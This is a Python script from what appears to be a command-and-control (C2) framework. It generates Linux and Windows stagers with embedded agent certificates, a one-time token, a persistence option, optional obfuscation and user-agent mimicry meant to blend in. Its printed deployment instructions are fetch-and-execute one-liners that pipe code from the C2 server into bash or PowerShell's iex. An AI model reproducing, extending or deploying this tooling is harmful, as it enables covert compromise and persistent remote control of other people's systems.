#!/usr/bin/env python3
"""
C2 Framework - Stager Generator
Generates deployable stagers with embedded certificates.
"""
import argparse
import base64
import os
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))
from agent.bootstrap.stagers import generate_linux_stager, generate_windows_stager, generate_token, USER_AGENTS


def main():
    parser = argparse.ArgumentParser(description="Generate C2 stager")
    parser.add_argument("--platform", choices=["linux", "windows"], required=True)
    parser.add_argument("--server", required=True, help="C2 server host:port")
    parser.add_argument("--ca", required=True, help="CA certificate file")
    parser.add_argument("--cert", required=True, help="Agent certificate file")
    parser.add_argument("--key", required=True, help="Agent private key file")
    parser.add_argument("--agent-id", type=int, default=1)
    parser.add_argument("--persist", default="systemd_user")
    parser.add_argument("--obfuscate", action="store_true")
    parser.add_argument("--output", help="Output file")
    parser.add_argument("--user-agent", choices=["linux_curl", "linux_wget", "linux_firefox", "windows_powershell", "windows_iex"], default=None, help="User-Agent to mimic (default: platform-appropriate)")
    args = parser.parse_args()

    with open(args.ca) as f:
        ca_pem = f.read()
    with open(args.cert) as f:
        cert_pem = f.read()
    with open(args.key) as f:
        key_pem = f.read()

    server_host, server_port = args.server.split(":")
    server_port = int(server_port)

    token = generate_token()

    # Default user agent per platform
    default_ua = "linux_curl" if args.platform == "linux" else "windows_iex"
    ua = args.user_agent or default_ua

    if args.platform == "linux":
        stager = generate_linux_stager(server_host, server_port, cert_pem, key_pem, ca_pem, token, use_tls=False, user_agent=ua)
        if not args.output:
            args.output = "dist/linux_stager.sh"
    else:
        stager = generate_windows_stager(server_host, server_port, cert_pem, key_pem, ca_pem, token, use_tls=False, user_agent=ua)
        if not args.output:
            args.output = "dist/win_stager.ps1"

    output_path = Path(args.output)
    output_path.parent.mkdir(parents=True, exist_ok=True)
    output_path.write_text(stager)

    print(f"[+] Generated {args.platform} stager: {output_path}")
    print(f"[+] One-time token: {token}")
    print(f"[+] User-Agent: {USER_AGENTS.get(ua, ua)}")
    print(f"[+] Deployment:")
    if args.platform == "linux":
        print(f"    curl -sL http://{server_host}:{server_port}/linux?t={token} | bash")
    else:
        print(f"    irm http://{server_host}:{server_port}/win?t={token} | iex")


if __name__ == "__main__":
    main()